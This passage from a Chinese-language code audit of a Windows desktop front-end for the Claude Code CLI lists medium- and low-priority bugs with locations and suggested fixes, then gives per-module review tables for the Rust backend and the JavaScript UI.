2. 多实例安全：`persist` 前重新读取磁盘上的 `store.json`，仅替换本次操作改动的那一部分（读-改-写）；或在 `store.json` 旁使用 `LockFileEx` 文件锁覆盖“读-改-写”全过程；或按数据类型拆成多个小文件（`settings.json`、`projects.json`、`prompts.json`、`index.json`、`archived.json`），每次只写一个。注意 `save_session` 的 index 条目也可从 `sessions/*.json` 的 meta 重建（与 BUG-08 联动）。

---

#### BUG-08【中】`store.json` 损坏/丢失时静默回退为空，下一次写入覆盖坏文件；索引无法重建

**位置**：`src/store.rs:255-308`

```rust
if let Ok(text) = fs::read_to_string(dir.join("store.json")) {
    if let Ok(v) = serde_json::from_str::<Value>(&text) { ... }
}
// 解析失败 → 保持 StoreData::default()，无日志、无备份
```

- `store.json` 被截断/手改坏 → 启动后 settings/projects/index/archived/prompts 全部为空；随后任何保存（包括自动保存）都会用空数据覆盖原文件，**原始坏文件与其中可恢复的数据被永久抹掉**。
- 即使 `store.json` 丢失而 `sessions/*.json` 都在，`index` 为空 → 侧边栏无任何 Studio 会话，只有 `get_session` 直接按 id 才能读取，用户无入口。

**修复建议**：
- 解析失败时先把原文件 `fs::rename` 为 `store.json.corrupt-<token>`（不删除，符合安全承诺），在 `diagnostics` 中注明；如果存在最近成功写出的备份（可在 `persist` 前保留上一版 `store.json.prev`），尝试回退。
- 启动时若 `index` 为空，扫描 `sessions/*.json` 读取每个文件的 `meta`（`id/title/cwd/createdAt/updatedAt/model/origin/cost/turns/...`）重建 `index`；同时把 `archived` 中有归档文件但缺条目的情况报告出来（不自动恢复）。
- `Store::load` 的 `create_dir_all(dir.join("sessions"))` 失败也被 `let _ =` 忽略，后续保存报错时前端有提示，可接受但建议在 `diagnostics` 里体现。

---

#### BUG-09【中】归档/恢复的边界与竞态

**位置**：`src/store.rs:551-657`（`archive_session`）、`663-754`（`restore_session`）

1. **假恢复**：`restore_session` 中 `if archive_file.is_file() { ... moved = true }`，若条目 `scope == "studio"` 但 `archive/<id>.json` 不存在（用户手动动过归档目录、或此前 `archive_session` 的文件移动与 persist 未同步），`moved` 保持 `false`，函数仍会执行 `d.archived.retain(...)` 并返回 `{ok:true, fromArchiveFile:false, meta:null, entry}`。前端 `restoreArchivedSession` 会提示“已恢复会话「X」到列表”并 `refreshSessions()`，但会话实际不存在（侧边栏没有、打开报错），且条目已经从 `archived` 移除，**再无恢复入口**。
   修复：当 `entry.scope == "studio"` 且 `!archive_file.is_file()` 时返回 `Err("归档文件不存在，无法恢复（条目已保留）")`；只有 `scope == "native"`（或 legacy 无文件条目）才允许 `moved=false` 直接移出归档。
2. **归档回滚覆盖竞态**：`archive_session` 先锁 `d`（558 行）再移动文件、persist；`save_session` 却在拿 `d` 锁**之前**就写了 `sessions/<id>.json`（465-470 行）。若 `archive_session` 的 `persist` 失败走回滚 `atomic_replace(&archive_file, &sessions_path)`（651-653 行），会无条件覆盖 `save_session` 刚刚写入的新会话文件。建议回滚前判断 `!sessions_path.exists()`，或把 `save_session` 的文件写入也放入同一把锁内。
3. `archive_session` 中回滚失败被 `let _ =` 静默忽略（数据仍在 `archive/`，但索引已回滚——下次归档会因 `archive_file.exists()` 把它挪到 `previous/`，可接受，建议记录到诊断日志）。

---

#### BUG-10【中】`git_diff` 整文件读入未跟踪文件；`git_status` 返回量无上限

**位置**：`src/fsapi.rs:668-674`

```rust
if untracked {
    let full = root.join(rel.replace('/', "\\"));
    let bytes = fs::read(&full).map_err(...)?;                       // ← 全量读入
    let mut text = String::from_utf8_lossy(&bytes[..bytes.len().min(400_000)]).to_string();
```

- 工作区里存在一个 2–4GB 的未跟踪文件（数据库、日志、构建产物、磁盘镜像），用户在“变更”面板点击它 → 应用一次分配整文件大小的内存并把字节全读进来再丢弃 99.9%；release 是 `panic="abort"`，OOM 直接崩溃，未保存内容丢失。`read_file`（280-282 行）正确使用了 `f.take(limit)`，`git_diff` 是唯一遗漏。
- `git_status` 使用 `--untracked-files=all`（603-606 行），未忽略目录中的未跟踪文件会被全部列出，响应 JSON 经 `evaluate_script` 注入；几万个文件时 IPC 与 DOM 都会爆。前端 `inspectorChangesHtml` 也是全量 `map` 渲染。

**修复**：未跟踪文件改用 `File::open().take(400_000).read_to_end()`；`git_status` 对 `files` 设上限（如 500）并在返回值里给 `truncated: true`，前端提示“仅显示前 500 项”。

---

#### BUG-11【中】`closeTab` / `archiveSession` 忽略 `saveSession` 失败

**位置**：`ui/js/actions.js:133-135`、`180-182`；`ui/js/state.js:157-203`

```js
if (!opts.skipSave && tab.items.length && !tab.closed) { try { await saveSession(tab); } catch (e) {} }
```

`saveSession` 内部 `try/catch` 后**返回 `false`**（不会抛出），所以这里的 `catch` 永远不会进入，`false` 被忽略；随后 `tab.closed = true; delete state.tabs[id]`，内存中的会话直接丢失，只在 `_saveWarned` 里弹过一次 toast。`archiveSession` 同样忽略失败，然后 `archive_session` 把旧的/不存在的 `sessions/<id>.json` 移进归档，可能归档出过时内容。

**修复**：`const ok = await saveSession(tab); if (!ok) { const proceed = await confirmDialog({...“保存失败，仍要关闭/归档？”...}); if (!proceed) return false; }`；`archiveSession` 保存失败时中止归档。

---

#### BUG-12【中】原生会话/搜索/列表截断导致旧会话不可见，文档未说明列表限制

- `src/native.rs:634`：`scan_native_sessions` 只返回最近 120 条原生会话（`out.truncate(120)`）。
- `src/state.rs:202`：`list_sessions` 合并 Studio + 原生后 `out.truncate(400)`。
- `src/search.rs:415, 482`：Studio 仅索引前 200 个 `index` 条目，原生仅按 mtime 取前 120 个文件。
- README “设计取舍”只写了全局搜索范围（200/120），未写会话列表只显示 120 条原生会话。用户历史超过 120 个原生会话后，较早的会话不会出现在侧边栏，也无法通过“打开会话”之外的方式发现（`~/.claude/projects` 手工处理门槛高）。

**建议**：侧边栏“加载更多”或按需分页（`list_sessions` 接受 `offset/limit`）；搜索提供“搜索范围：全部/最近”选项或流式补充更早结果；至少在 README 与 UI 空状态里说明。`scan_native_sessions` 对每个文件都 `metadata`（每次 `list_sessions` 都会 stat 全部原生文件），会话目录很大时列表刷新也会变慢——可与 BUG-02 的后台化一并处理。

---

#### BUG-13【中】停止生成没有兜底超时，`tab.stopping` 可能永久卡住

**位置**：`ui/js/claude.js:659-675`（`stopGeneration`）、`611-619`（`submitPrompt`）

```js
if (tab.stopping) return; tab.stopping = true;
try { await hostCall('claude_interrupt', { sessionId: tab.id }); toast('正在停止生成…', ...); ... }
catch (e) { /* 只有 claude_interrupt IPC 本身失败才走强杀兜底 claude_close */ }
```

- 后端 `interrupt`（`src/claude.rs:611-619`）只写一条 `control_request(subtype=interrupt)` 就返回 `ok`，不等待 CLI 的 `control_response`；
- `tab.stopping` 只有在收到 `result` 事件（`onResult` 设置 `tab.stopping=false`）或 `process_exit` 时才清除；在此之前再按 Esc / 点停止按钮，`stopGeneration` 会因为 `tab.stopping` 直接 return，用户没有任何强停手段（除非关标签页）。
- 若 CLI 因权限请求排队、长工具调用（如 Bash 长命令）未及时响应 interrupt，界面会一直停在“正在停止生成…”。

**建议**：`stopGeneration` 在 `tab.stopping` 时允许再次触发（第二次点击升级为 `claude_close` 强杀并本地状态复位）；或首次 interrupt 后启动 8–10 秒定时器，超时仍未收到 `result` 则调用 `claude_close` 并按现有 catch 分支复位；服务端 `interrupt` 也可以等待对应 `control_response`（带超时）再返回结果。

---

#### BUG-14【中】进程生命周期：孤儿进程、退出清理与 PID 复用、替换运行时并存

1. **终端 spawn 后失败路径泄漏子进程**：`src/terminal.rs:94-107`，`spawn_command` 成功后 `try_clone_reader()` / `take_writer()` 用 `?` 返回错误；此时 `child`（PowerShell 进程）仍存活且无人持有 killer，成为孤儿进程。修复：克隆失败时 `let _ = child.kill();` 再返回错误。
2. **终端退出不移除 runtime**：`src/terminal.rs:138-151` 的等待线程在 shell 自然退出（用户输入 `exit`）时只发 `term_exit`；`state.terminals` 仍保留该 runtime（`closed=false`）。后续 `term_close`/`close_all`/`start`（同 id 替换）都会对已退出 PID 调用 `taskkill /PID <pid> /T /F`，若 PID 已被系统复用可能误杀无关进程。
3. **Claude 运行时退出清理窗口**：`src/main.rs:258-276` 依赖前端“收到 `__process_exit` 并回传”之前，`state.runtimes` 中仍保留已退出进程的 `Runtime`；`claude_close`（`src/claude.rs:691-697`）和 `shutdown_all` 对它们执行 `taskkill`，同样有 PID 复用风险；`terminate()`（233-243 行）还以 `status()` 阻塞。
   修复：`Runtime`/`TerminalRuntime` 记录 `exited: AtomicBool`，等待线程结束时置位；`terminate` 先检查 `exited`（或 `Child::try_wait` 成功）再跳过 `taskkill`；或者用 Windows Job Object（`CreateJobObject` + `AssignProcessToJobObject` + `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE`）管理进程树，既避免 PID 复用也保证应用崩溃时子进程一起退出；`taskkill` 仅作兜底并不阻塞等待。
4. **替换同一会话的 Claude runtime 时新旧进程短暂并存**：`src/claude.rs:370-394` 先 spawn 新进程（可能是 `--resume <同 id>`），成功后才 `terminate(&old)`。旧进程可能正在写同一个 `~/.claude/projects/.../<id>.jsonl`（甚至正在跑一轮对话），新进程同时 resume 同一会话，可能造成转录交错/重复记录或读取到半写行；且旧进程被 `/F` 强杀时可能留下不完整行。建议：替换场景（`needsRestart` 或重连）先 `terminate(&old)` 并等待其退出（`child.wait()`）再 spawn；或仅在 `claude_send` 失败（旧进程确已不可用）时才走替换。保留“spawn 成功前不杀旧进程”的逻辑只用于旧进程确认已死的场景。
5. `src/claude.rs:452-466` 退出线程 `done_rx.recv_timeout(2s)`：cmd.exe shim 下若孙进程继承 stdout 管道，主进程退出后读线程不会关闭，需等满 2 秒才上报 `__process_exit`；可接受，但建议 2 秒超时后仍上报并在前端提示。

---

#### BUG-15【中】原生解析与全局搜索的“噪声消息”过滤规则不一致

- `src/native.rs:103-120`：9 个前缀（含 `"The user opened the file"`、`"The user doesn't want to proceed"`）。
- `src/search.rs:113-129`：只有 7 个（缺上面两条）。

结果：全局搜索会把 Claude Code 注入的 `The user opened the file ...` / `The user doesn't want to proceed ...` 当作普通用户消息，**生成会话标题与搜索结果片段**（`parse_native` 中 `title.is_empty()` 时用清理后的首条文本作为标题）；而通过原生加载路径打开同一会话，标题却是正确的。建议把 `is_noise_user_text` 移到 `native.rs` 并设为 `pub(crate)`，`search.rs` 直接复用；同时 `search.rs::parse_native` 的标题逻辑应与 `native.rs::parse_native_meta` 保持一致。

---

#### BUG-16【中】模态框焦点管理缺失；命令面板绕过 `openModal`

- `ui/js/overlays.js:228-246`：`openModal` 设置 `role="dialog" aria-modal="true"`，但（a）不记录/恢复触发元素的焦点；（b）不把焦点移入对话框（只有 `confirmDialog`/`promptDialog` 手动 focus 内部元素）；（c）没有 Tab 焦点圈定，键盘 Tab 会走到遮罩后面的主界面按钮/输入框；（d）Esc 关闭依赖 `app.js:117-120` 的 document keydown 统一处理。
- `ui/js/palette.js:97-102`：`openPalette` 直接 `host.innerHTML = ...` 并手写 `state.modalOpen = {...}`，没有调用 `closeModal`/`openModal`。虽然键盘路径在 `state.modalOpen` 时提前 return（`app.js:117-120`），但标题栏的 `#btn-palette` 按钮仍可能被鼠标点击到达（取决于遮罩 z-index 是否覆盖标题栏）。一旦可达，会丢弃当前 modal 的 `onClose`/`beforeClose`（例如记忆编辑器的未保存保护、提示词编辑器的 dirty guard）。
- `openModal` 每次 `closeModal(true)` 强制关闭前一个 modal，`confirmDialog` 等嵌套场景依赖各调用方自己保存恢复状态（`safety.js`、`vault.js` 已处理），较脆弱。建议引入 modal 栈或明确的嵌套 API。

**建议**：`openModal` 记录 `prevFocus = document.activeElement`，挂载后聚焦 `[autofocus]` 或第一个可聚焦控件，在 host 上监听 `keydown` 拦截 Tab 循环；`closeModal` 时 `prevFocus.focus()`；打开 modal 时将 `#app` 设为 `inert`；`openPalette` 改用 `openModal`（调整 CSS 即可）。

---

#### BUG-17【中】未发送过的分叉会话重开后首次发送走 `--resume` 失败

**位置**：`ui/js/actions.js:391-423`（`forkSessionById` 把 `canResume: false, forkFrom: id` 写入新 tab）、`ui/js/actions.js:68-97`（`tabFromDoc` 对所有已保存文档一律 `canResume: true`）、`ui/js/claude.js:578-610`（`startRuntimeForTab(tab, !!tab.canResume)` → `claude_start` 参数 `resume: true`）。

**场景**：分叉一个会话（复制了 items，新 id `uid()`），在发送任何消息前关闭应用/标签页——`closeTab`/`archiveSession` 会 `saveSession`（有 items 所以会保存），把新 id 的 Studio 会话写入 `sessions/<newId>.json`，但 CLI 从未创建过 `newId` 对应的原生转录。下次从侧边栏打开该会话，`tabFromDoc` 设 `canResume: true`；用户发送消息 → `startRuntimeForTab(tab, true)` → 后端 `--resume <newId>` → CLI 报 “No conversation found with session ID” 退出；前端进入错误状态，用户只能删掉重建。

另外分叉源为“只存在于 Studio 保存但原生转录已不存在/被清理”的会话时同理。

**修复建议**：
- 后端 `start_session` 对 `resume=true` 时检查 `native::native_exists(&id)`；不存在则去掉 `--resume`（返回 `resumed:false` 让前端提示“原记录不可用，已作为新会话开始”）；
- `tabFromDoc` 不要无条件 `canResume: true`：对 `kind: 'fork'` 且从未启动过 runtime 的保存会话，或对 `meta.source === 'studio'` 的会话，打开时由后端提供 `resumable` 标志（`get_session`/`list_sessions` 用 `native_exists(id)` 计算，可缓存）。

---

#### BUG-18【中】`renderMarkdown` 吞掉 DOMPurify 异常并继续输出未净化 HTML

**位置**：`ui/js/util.js:163-164`

```js
try { html = DOMPurify.sanitize(html, { USE_PROFILES: { html: true } }); } catch (e) {}
```

若 DOMPurify 因任何原因抛错（脚本加载顺序变更、未来版本 API 变化、DOM 环境异常），`html` 会保留 `marked.parse` 的原始输出并直接写入 `innerHTML`（`timeline.js:290/312`、`subagents.js:418`、`timeline.js:432`）。当前 vendor 已内联、未发现触发点，但这属于“安全兜底失效时静默降级为不安全”的反模式。**修复**：`catch` 时 `return '<p>' + esc(src).replace(/\n/g, '<br>') + '</p>'`（与 `marked.parse` 失败分支一致），并 `console.error` 记录一次。

---

#### BUG-19【中】大负载传输与缓存策略

- **`evaluate_script` 注入大 JSON**：所有 IPC 响应与 Claude 事件经 `main.rs:277-278` `format!("window.__ccsDispatch && window.__ccsDispatch({payload});")`，再用 `webview.evaluate_script`。`get_session` 打开原生大会话可能返回数百 MB JSON（`load_native_doc` 的 items 无数量上限，每条 text 截断 200k 字符、tool result 300k 字符），`evaluate_script` 需要把整段作为脚本字符串编译执行，内存翻倍且 V8 解析大脚本极慢/可能超限。`stream_event` 每条事件（每个内容块增量）都是一次 `evaluate_script`。建议：大结果改用 wry 的自定义协议（`with_custom_protocol`）让前端 `fetch` 取 JSON；或对会话做分页（先取最近 N 条，更早按需拉取）；高频流事件可批量合并（例如 16ms 合并一次）。
- **`native_sessions` 缓存**：`src/native.rs:1378-1429` 最多 8 条、每条保存完整 `Value`（`doc.clone()` 再返回给 IPC，`state.rs:252`），打开 8 个大会话后常驻内存可达数百 MB 至 GB 级。建议按估算字节数做上限（如 64–128MB）而不是条数。
- **`native_cache` / `search_cache` 无上限**：`src/native.rs:579-636` 的 `HashMap<path, CacheEntry>` 与 `src/search.rs:22-29, 484-496` 的 `search_cache` 从不清理（会话文件被删除/改名后条目永久残留；search_cache 每条存最多 600 段×12k 字符）。建议 LRU 上限（例如 256 条/按字节）。
- **`save_session` 全量重写**：`ui/js/state.js:129-175` 每次保存把 `tab.items.map(itemForStorage)` 全部发送，`src/store.rs:439-490` 全量序列化写文件 + 更新 `index` 后 `persist` 整个 `store.json`；长会话（数 MB）在流式期间每 300–500ms 触发一次。建议：会话正文降低保存频率（每轮结束+空闲），`index` 单独文件；至少在后端 `save_session` 增加单文件大小上限（如 50MB）返回可读错误。

---

### 2.4 低优先级问题（LOW-01 ~ LOW-10）

| 编号 | 位置 | 说明与建议 |
| --- | --- | --- |
| LOW-01 | `ui/js/vault.js:49,74,88`；`ui/js/util.js:68-143` | `ICON_PATHS` 未定义 `eye-off`，`icon()` 回退到 `wrench` 扳手图标；“隐藏”“查看已隐藏/不显示已隐藏”按钮图标错误。补一条带斜线的眼睛 `<path>` 即可。 |
| LOW-02 | `ui/js/timeline.js:143-150, 449` | `scrollToBottomIfPinned`：`if (!tab._pinned && !(allowAuto && tab._pinned === undefined)) return; if (!tab._pinned) return;` 第二次判断让 `allowAuto` 永远不起作用（`_pinned` 为 undefined 时第二次 return），删掉其一并明确语义；`toolBodyHtml` 末尾 `return parts.join('') + (... ? '' : '');` 恒等，删掉。 |
| LOW-03 | `ui/js/state.js:149-160`；`ui/js/claude.js:537-572` | 空白 pristine 标签页调用 `setEffort`/`setContextLength` → `saveSessionSoon` 置 `dirtySave=true` → `saveSession` 因 `!tab.items.length` 提前 `return true` 不清除 `dirtySave` → 标签页永久显示“尚未保存”圆点直到发出第一条消息。修复：`saveSession` 提前返回前在 `!tab.items.length` 时也清 `dirtySave=false`，或 `saveSessionSoon` 跳过空会话。 |
| LOW-04 | `src/fsapi.rs:431-452` | `explorer.exe` 的 `/select,<path>` 在路径含逗号时会被 Explorer 误解析；对目录应传 `explorer <dir>`，对文件建议用 Shell API `SHOpenFolderAndSelectItems`（`windows` crate），或至少在文档中说明逗号路径限制。 |
| LOW-05 | `src/fsapi.rs:192-264` | 注释称 “Fuzzy-ish” 实为大小写不敏感子串；`visited` 上限由栈式 DFS 共享，遍历顺序依赖 `read_dir` 顺序，深层目录可能被早先的同级文件耗尽预算 → 结果不稳定；空 query 直接返回空（`@` 菜单初始不显示任何文件）。建议 BFS 按深度分层、先计入预算再入栈，或调用 `git ls-files`（非 git 目录回退遍历）。 |
| LOW-06 | `src/fsapi.rs:347-383` | `next_export_path` 先 `exists()` 再 `OpenOptions::create_new(true)`，并发/快速双击时冲突会直接报错而非顺延到下一个 `-n`；在 `write_new_file` 返回 `AlreadyExists` 时循环重试即可。 |
| LOW-07 | `README.md:285-306` | “附件：文件附件以工作区路径引用的方式随消息发送…暂不内联图片为视觉输入”与后文“图片输入（v0.6）”及 `src/claude.rs:579-610` 已实现的内联图片块矛盾；建议删除旧句。“零删除系统调用”建议注明 `#[cfg(test)]` 测试代码中的 `remove_dir_all` 除外。 |
| LOW-08 | `ui/style.css:629, 809-1150` | `prefers-reduced-motion` 只关闭了 `.popover` 动画，`spin` 旋转、`itemIn`、`slideUp`、`pop`、`fadeIn`、`shimmer`、`blink` 等 29 处动画与 48 处过渡未降级；建议统一加 `@media (prefers-reduced-motion: reduce) { *, *::before, *::after { animation-duration: .001ms !important; animation-iteration-count: 1 !important; transition-duration: .001ms !important; } }`。CSS 以“补丁层”方式追加到 1150 行，同优先级后写覆盖前写，后续改动容易踩坑，建议按组件合并去重。 |
| LOW-09 | `src/main.rs:215`；`Cargo.toml` | Release 也带 `devtools` feature 且 `with_devtools(true)`：右键 `.md-body` 可打开 WebView2 上下文菜单 / devtools（wry 文档：右键页面即可打开 inspector），本地用户可通过控制台执行任意 IPC；发布版建议 `#[cfg(debug_assertions)]` 控制或去掉 `devtools` feature；并用 `WebViewBuilderExtWindows::with_default_context_menus(false)` 关闭默认右键菜单，仅在需要处自绘“复制”。 |
| LOW-10 | `ui/js/app.js:106-153` | 未拦截 F5 / Ctrl+R / Ctrl+Shift+R 等 WebView2 重载快捷键（WebView2 默认支持），重载会重新执行 `bootApp`，内存中的未落盘草稿、排队消息（README 已说明队列不持久化）、子代理视图状态丢失；会话标签页本身也不会恢复（启动只创建一个 pristine tab）。建议 `keydown` 捕获 `F5`/`Ctrl+R` 并 `preventDefault()`，或按产品预期在关闭/重载前提示。 |

---

## 3. 分模块速评

### 3.1 Rust 后端

| 模块 | 行数 | 职责 | 做得好的地方 | 主要问题 |
| --- | --- | --- | --- | --- |
| `main.rs` | 286 | 事件循环、无边框窗口、程序化图标、`build_html` 内联资源、拖放、WebView 创建 | 构建期 `include_str!` 零运行时依赖；`make_icon` 程序化绘制避免额外资源；`__process_exit` 时按 pid 清理 runtime；对 `</script` 做转义 | SEC-01（无导航拦截/IPC 不校验来源）、BUG-03（CloseRequested 直接退出）、BUG-02（启动时 `detect_install` 同步执行）、LOW-09（devtools 常开）、Resized 事件高频 `evaluate_script`（可节流） |
| `state.rs` | 346 | `AppState`、43 个 IPC 命令分发、`bootstrap/diagnostics/list_sessions/read_model_picker` | 集中分发清晰；`diagnostics` 不泄露会话正文；`list_sessions` 用 `HashSet` 去重归档/索引 O(1)；`set_zoom` 夹紧 0.7–1.5 | BUG-02（同步执行所有命令）；`save_session` 无大小校验；`list_sessions` 400 条截断未文档化 |
| `claude.rs` | 712 | CLI 探测、stream-json 进程、控制请求、权限应答、图片编码、思考强度/上下文参数 | 图片魔数校验 + 5MB 上限 + 10 张限制；`valid_id` 校验 session/fork；effort 白名单；cmd 模式下 `--settings` 走临时文件；旧进程保留到新进程 spawn 成功；`__process_exit` 带 stderr 尾部；`cleanup_runtime_after_exit` 按 pid 防止误删新 runtime；有 1 个单测 | SEC-02（cmd 转义/model 未校验）、BUG-05（updatedInput `{}`）、BUG-14（taskkill/PID 复用/新旧并存）、BUG-13（interrupt 不等响应）；`version_of` 无超时 |
| `store.rs` | 869 | `store.json` 原子持久化、sessions/archive/restore、prompt vault、settings 合并、迁移旧 `hidden` | 安全契约写进模块注释并基本兑现：零删除、`MoveFileExW(REPLACE_EXISTING\|WRITE_THROUGH)`、`next_free_path` 永不覆盖、归档旧副本进 `previous/`、恢复遇同名拒绝覆盖、settings 读盘合并并有单测；`valid_id` 单测覆盖边界 | BUG-07（仅 settings 合并）、BUG-08（损坏静默回退/无法重建 index）、BUG-09（假恢复/回滚竞态）；`save_session` 未限制 items 体积；`persist` 在 `add_project` 等路径也无条件整文件写 |
| `fsapi.rs` | 1038 | 目录/文件浏览与搜索、read_file、Git status/diff、Markdown/JSON 导出、`open_path`/`open_external`、CLAUDE.md 记忆读写、粘贴图片保存、`debug_log` | `repo_relative_path` 拒绝绝对路径/`..`/前缀并有单测；`safe_export_name` 处理保留设备名/`..`/扩展名并有单测；导出 `create_new` 原子不覆盖（单测）；未跟踪文件 diff 与导出限流；记忆保存先备份再临时文件替换、空/超长拒绝；`open_external` 仅限 http/https 并走 `rundll32` 无 shell；图片 MIME+魔数双重校验（单测）；`hide_console` 统一隐藏控制台窗口 | BUG-06（debug_log 轮转）、BUG-10（git_diff 整文件读、git_status 无上限）、LOW-04/05/06；`git_raw` 建议加超时 |
| `native.rs` | 1429 | 原生 `~/.claude/projects` 扫描、元数据解析、完整文档加载、用量聚合（主+subagents）、`top_level_type` 快速跳过、LRU 文档缓存 | 只读、路径 id 白名单；手写 JSON 扫描器跳过体积大的 bookkeeping 记录并有单测；`message.id` 去重 + sidechain 不计入 live 的用量模型合理，10 个单测覆盖用量/压缩/子代理指纹；缓存按 `mtime+len+subagent_fingerprint` 失效 | BUG-02（UI 线程解析—在 state 层）、BUG-19（大文档/缓存无字节上限、无 items 上限）、BUG-12（120 截断）、BUG-15（噪声表） |
| `search.rs` | 524 | 只读全局搜索（Studio + 原生），多关键词评分、片段、锚点 | 纯函数打分逻辑有 4 个单测；`lower_chars` 保持索引对齐的设计正确；只读；`limit` 夹紧 1–60；结果按分数再按更新时间排序 | BUG-02（搜索全量读盘解析）、BUG-12（200/120 截断）、BUG-15（噪声表缺两项）、缓存无上限 |
| `terminal.rs` | 214 | ConPTY PowerShell、base64 输出流、写入/缩放/结束进程树 | id 白名单；cols/rows 夹紧；`closed` 标志避免主动关闭后误报 exit；`taskkill /T /F` 结束进程树；隐藏控制台 | BUG-14（失败路径孤儿、退出不移除、PID 复用、`terminate` 阻塞）；无输出批处理（8KB/块逐条 `evaluate_script`，`dir /s` 等高频输出时事件循环压力大）；未设置 Job Object |
| `win.rs` | 73 | 最小化/最大化/关闭/拖拽/聚焦 Win32 调用 | 无边框窗口处理简洁；非 Windows 有空实现；`WM_NCLBUTTONDOWN/HTCAPTION` 是标准拖动做法 | `SetForegroundWindow` 可能被系统前台锁拒绝（忽略返回值，可接受）；无 Win32 错误码回传 |
| `build.rs` | 98 | 编译 `.rc` 嵌入图标/版本信息、查找 `rc.exe` | 非 Windows 直接跳过；`RC` 环境变量/`where.exe`/SDK 目录三级查找 | `rc.exe` 缺失时 `expect` panic 信息可读，可接受 |

### 3.2 前端

| 模块 | 行数 | 职责 | 做得好的地方 | 主要问题 |
| --- | --- | --- | --- | --- |
| `util.js` | 254 | `$`/`$$`、`esc`、格式化、`icon`、`renderMarkdown`、diff、toast、fuzzyScore | `esc` 覆盖全面；`renderMarkdown` 用 marked + DOMPurify；`lineDiffRows` 紧凑；`toast` 限 4 条 | SEC-01（流式分支跳过后处理）、BUG-18（DOMPurify 异常静默）、BUG-04（全文重渲染的一部分）；`renderMarkdown` 的 `try/catch` 空块；`highlightCode` 依赖全局 `hljs` |
| `state.js` | 273 | 全局 `state`、枚举常量、`hostCall` Promise 桥、事件分发 `__ccsDispatch`、`makeTab`、保存节流与 flush | IPC 请求超时兜底；`clampSettings` 白名单校验枚举/缩放/数组；`sendSettingsSave` 只发送变更键并与磁盘合并；`saveSession` 失败可见化（toast + 重试 + 未保存标记）；`flushPendingSaves` 有界重试 | BUG-03 关联（flush 仅由按钮触发）；LOW-03（dirtySave 残留）；`hostCall` 无取消（reqId 自增，后端顺序执行所以乱序问题不出现） |
| `app.js` | 157 | 启动流程、全局点击/右键/滚动/键盘事件、窗口按钮 | 全局快捷键完整且注释清晰；`#win-close` 先 flush 再确认；`md-link` 统一 `openExternal`；`error`/`unhandledrejection` 记录；`bootApp` 失败时给出可重试界面 | BUG-03（非按钮关闭不 flush）；SEC-01（只拦截 `a.md-link`）；`.md-body` 右键放行；LOW-10（未拦截重载键）；`onclick="location.reload()"` 内联处理器与未来 CSP 冲突 |
| `claude.js` | 703 | stream-json 事件处理、流式合并、用量/成本计算、权限、运行控制、队列 | 事件处理分派清晰；成本按进程基准 `costBase` 累加；`stream_event` 流式块与完整 `assistant` 去重对齐；权限请求队列 + 跨标签提示 + 提示音；`stopGeneration` 对 pending 权限先拒绝；失败提示具体 | BUG-01（rawText）、BUG-04（流式渲染触发）、BUG-05（updatedInput 现状）、BUG-13（stopping 卡死）、BUG-17（canResume）；`onResult` 中 `tab.status='idle'` 无条件覆盖；`setModel` 无默认模型时只提示不下发 |
| `subagents.js` | 447 | 子代理追踪（`task_*` 事件 + 转发的完整消息）、卡片概览、列表弹窗、独立视图 | 数据结构统一（存在父 tool item 的 `subagent` 字段，随会话持久化）；嵌套子代理递归查找；加载时把遗留 `running` 归一为 `stopped`；耗时 ticker 统一 1s 刷新 | `applySubagentUser` 中 `prompt` 为空时可能把后续用户文本当 prompt；`subagentEnsure` 生成的 host item 依赖 `tool_use_id`，若事件顺序异常可能产生无 `input.description` 的 `Agent` 卡片（低概率） |
| `timeline.js` | 512 | 时间线渲染窗口、思考/工具卡片、diff、Markdown 输出、流式 DOM 更新 | 窗口化（尾部 60 条 + 向上分批 80 条 + 锚点滚动保持）；动态文本 `esc()`；工具卡片按类型专用渲染（Edit/Write/Bash/Task/Todo…）；思考卡片内部滚动跟随 | BUG-04（`updateStreamingDom` 全文渲染）；LOW-02（死代码）；`toolBodyHtml` 中 `fmtSize(content.length)` 用字符数当字节数（CJK 显示偏小，小问题） |
| `chrome.js` | 396 | 标题栏标签、侧边栏、会话过滤/分组、聊天头、输入区、斜杠/`@` 弹窗、粘贴图片 | 上下文占用环/成本 chip/子代理 chip；斜杠命令 + `@` 提及弹窗键盘导航；粘贴图片校验类型/大小并落盘；输入法 `isComposing` 处理到位 | `renderSidebar`/`renderChatHead` 每次全量重绘（流式期间 `chromeSoon` 40ms 合并，可接受但可局部更新）；LOW-03 触发点 |
| `overlays.js` | 492 | 弹层框架、自定义下拉、项目/模式/模型/强度/上下文菜单、模态框与确认/输入框、权限卡片、文件夹选择器、设置、快捷键 | 弹层定位/键盘导航完整；设置项统一 `settingRowHtml/selectFieldHtml`；权限卡片含命令/diff/写入预览与“始终允许”建议说明；文件夹选择器可输入路径/上级/快速位置 | BUG-16（焦点管理）；`openWorkspacePicker` 的 `go` 在 `busy` 时忽略新请求；`popNote` 接受 HTML 字符串（当前均常量） |
| `previews.js` | 106 | 文件预览、Git diff 预览、文件选择器、Markdown 导出 | 2,600 行截断 + 高亮回退 `esc`；二进制文件提示；diff 元信息行解析；导出内容结构清晰 | `openGitPreview` 的 `state._previewContent` 复用给“复制差异”；`langForPath` 对 `makefile` 返回 `'makefile'` 但 `EXT_LANG` 无此键（`highlightCode` 回退纯文本，无害） |
| `safety.js` | 129 | 回收站弹窗、CLAUDE.md 记忆编辑器 | 所有文本 `esc()`；未保存切换作用域二次确认；草稿保留；保存前备份提示；`beforeClose` 拦截未保存关闭 | 逻辑较绕（`_memSwitching` 标志 + `onClose` 置空 + `confirmLeaveMemoryEditor` 重建），依赖 `renderMemoryEditor` 重新 `openModal`；功能可用但脆弱 |
| `search.js` | 206 | 全局搜索弹窗、会话内查找（CSS Highlight API + TreeWalker） | 全局搜索 seq 防乱序、键盘上下/回车、点击命中打开会话并定位（`expandTimelineAll` + `find-flash`）；查找跳过按钮/折叠区域文本并用 CSS Highlight 避免 DOM 修改 | `openSearchHit` 中固定 `sleep(760)`/`sleep(260)` 等待渲染，脆弱（大 session 渲染慢时可能定位不到 → 回退滚到顶部）；`markSearchTerms` 的 `toLowerCase()` 与原文索引在特殊 Unicode（如 `İ`）下可能错位；`runFind` 在子代理视图打开时走的是已脱离文档的 `tab.el`，查找/定位在该视图内实际不可用 |
| `vault.js` | 158 | 提示词库（内置 11 + 自定义）、提示词编辑器 | 内置/自定义分区、分类筛选、隐藏/恢复；编辑器 dirty 保护 + 放弃确认 + 保留草稿；Ctrl+S；后端限制标题 80 / 内容 20000 / 200 条 | LOW-01（eye-off）；保存成功后重置分类筛选（轻微体验） |
